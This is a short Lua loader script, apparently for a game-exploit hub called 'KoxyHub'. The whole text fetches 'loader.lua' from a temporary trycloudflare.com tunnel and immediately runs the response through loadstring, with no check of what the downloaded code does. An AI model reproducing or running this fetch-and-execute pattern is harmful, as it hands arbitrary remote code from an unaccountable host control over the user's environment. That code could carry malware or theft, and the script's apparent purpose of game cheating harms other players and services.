local r=(request or http_request)({
    Url="https://regression-rich-transparent-florists.trycloudflare.com/loader.lua",
    Method="GET",
    Headers={["X-KoxyHub-Client"]="loader-v2"}
})
assert(r.StatusCode==200,"Loader unavailable")
assert(loadstring(r.Body))()
